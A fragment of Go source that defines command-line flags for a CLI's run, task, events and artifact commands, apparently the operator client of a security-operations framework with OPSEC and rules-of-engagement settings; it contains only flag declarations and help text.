	runCmd.Flags().StringVar(&runFlags.paramsJSON, "params-json", "", "raw JSON object of capability parameters (for arrays/numbers; cannot be combined with --param)")
	runCmd.Flags().BoolVar(&runFlags.wait, "wait", false, "wait for a terminal state and print the result")
	runCmd.Flags().DurationVar(&runFlags.timeout, "timeout", 30*time.Second, "overall wait timeout")
	runCmd.Flags().StringVar(&runFlags.idempotencyKey, "idempotency-key", "", "client idempotency key (default random)")
	runCmd.Flags().StringVar(&runFlags.traceID, "trace-id", "", "trace id (default random)")
	runCmd.Flags().BoolVar(&runFlags.force, "force", false, "human OPSEC override (never bypasses RoE)")
	runCmd.Flags().BoolVar(&runFlags.paramsHelp, "params-help", false, "print capability parameter hints and exit without creating a task")
	runCmd.Flags().StringVar(&runFlags.envelopeID, "envelope", "", "tactical envelope id covering this task")
	runCmd.Flags().Uint64Var(&runFlags.fencingToken, "fencing-token", 0, "lease fencing token")

	taskCmd.AddCommand(getTaskCmd, listTasksCmd)
	listTasksCmd.Flags().StringVar(&listTasksFlags.session, "session", "", "filter by session id")
	listTasksCmd.Flags().Uint32Var(&listTasksFlags.limit, "limit", 50, "maximum tasks")

	eventsCmd.Flags().Uint64Var(&eventsFlags.since, "since", 0, "only events with seq greater than this")
	eventsCmd.Flags().Uint32Var(&eventsFlags.limit, "limit", 100, "maximum events for non-follow mode")
	eventsCmd.Flags().BoolVar(&eventsFlags.follow, "follow", false, "stream events until interrupted")

	artifactCmd.AddCommand(getArtifactCmd)
	getArtifactCmd.Flags().StringVar(&artifactFlags.out, "out", "-", "output file, or - for stdout")
}
